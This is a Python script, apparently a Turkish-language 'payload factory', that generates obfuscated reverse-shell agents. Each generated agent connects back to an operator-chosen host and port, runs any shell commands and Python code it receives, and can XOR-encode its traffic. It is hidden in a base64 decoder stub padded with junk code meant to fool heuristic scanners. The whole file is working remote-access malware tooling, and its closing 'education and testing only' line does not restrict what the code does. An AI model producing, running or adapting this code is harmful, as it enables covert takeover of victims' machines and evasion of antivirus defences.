#!/usr/bin/env python3
import argparse
import base64
import random
import string
import os

# ZENCEFIL EFENDI - THE FACTORY
# "Her sanat eseri bir fabrikada dogmaz, ama her silah orada uretilir."

def generate_junk_code():
    """Generates harmless junk code to confuse heuristic scanners."""
    vars = [''.join(random.choices(string.ascii_lowercase, k=5)) for _ in range(5)]
    ops = ['+', '-', '*']
    code = []
    for _ in range(3):
        v = random.choice(vars)
        val = random.randint(1, 100)
        code.append(f"{v} = {val}")
    return "\n".join(code)

def obfuscate_payload(host, port, secure):
    """
    Creates a new agent script with the configured LHOST/LPORT.
    Apply basic obfuscation:
    1. Base64 encode the core logic.
    2. Wrap it in a decoder stub.
    3. Add junk comments.
    """
    
    # improved core logic template (minimized version of znet.py client)
    core_logic = f"""
import sys, socket, subprocess, os, time, threading

KEY = b'ZencefilEfendiSecretKey'
SECURE = {secure}
HOST = '{host}'
PORT = {port}

def xor(data, key):
    if not SECURE: return data
    output = bytearray(len(data))
    for i in range(len(data)):
        output[i] = data[i] ^ key[i % len(key)]
    return bytes(output)

def ghost_exec(code_data):
    try:
        exec_globals = globals().copy()
        import io
        from contextlib import redirect_stdout, redirect_stderr
        f = io.StringIO()
        with redirect_stdout(f), redirect_stderr(f):
            exec(code_data, exec_globals)
        output = f.getvalue()
        return output.encode() if output else b"[Ghost] Done."
    except Exception as e:
        return str(e).encode()

def run():
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.connect((HOST, PORT))
            while True:
                data = s.recv(4096)
                if not data: break
                if SECURE:
                    decoded = bytearray(len(data))
                    for i in range(len(data)): decoded[i] = data[i] ^ KEY[i % len(KEY)]
                    data = bytes(decoded)
                
                cmd = data.decode().strip()
                if cmd.startswith("GHOST:"):
                    _, l, c = cmd.split(":", 2)
                    while len(c) < int(l): c += s.recv(4096).decode()
                    res = ghost_exec(c)
                elif cmd.startswith("cd "):
                    try: os.chdir(cmd[3:].strip()); res =f"DIR: {{os.getcwd()}}".encode()
                    except Exception as e: res = str(e).encode()
                elif cmd == "exit": break
                else: 
                    try: res = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT)
                    except Exception as e: res = str(e).encode()
                
                if SECURE:
                    encoded = bytearray(len(res))
                    for i in range(len(res)): encoded[i] = res[i] ^ KEY[i % len(KEY)]
                    s.send(bytes(encoded))
                else:
                    s.send(res)
            s.close()
        except: time.sleep(5)

if __name__ == "__main__":
    run()
"""
    
    encoded_payload = base64.b64encode(core_logic.encode()).decode()
    junk = generate_junk_code()
    
    stub = f"""#!/usr/bin/env python3
# ZENCEFIL EFENDI AGENT
import base64
import sys

# {junk.replace(chr(10), chr(10)+"# ")}

try:
    _z = "{encoded_payload}"
    exec(base64.b64decode(_z))
except Exception:
    sys.exit()
"""
    return stub

def main():
    parser = argparse.ArgumentParser(description="Zencefil Efendi - Payload Factory")
    parser.add_argument("--lhost", required=True, help="Listener IP")
    parser.add_argument("--lport", required=True, type=int, help="Listener Port")
    parser.add_argument("--out", required=True, help="Output filename (e.g., agent.py)")
    parser.add_argument("--secure", action="store_true", help="Enable XOR encryption")
    
    args = parser.parse_args()
    
    print(f"[*] Fabrika calisiyor... Hedef: {args.lhost}:{args.lport}")
    payload = obfuscate_payload(args.lhost, args.lport, args.secure)
    
    with open(args.out, "w") as f:
        f.write(payload)
    
    print(f"[+] Ajan uratildi: {args.out}")
    print(f"[+] Boyut: {len(payload)} bytes")
    print("[!] GUVENLIK NOTU: Bu dosya sadece egitim ve test amaclidir.")

if __name__ == "__main__":
    main()
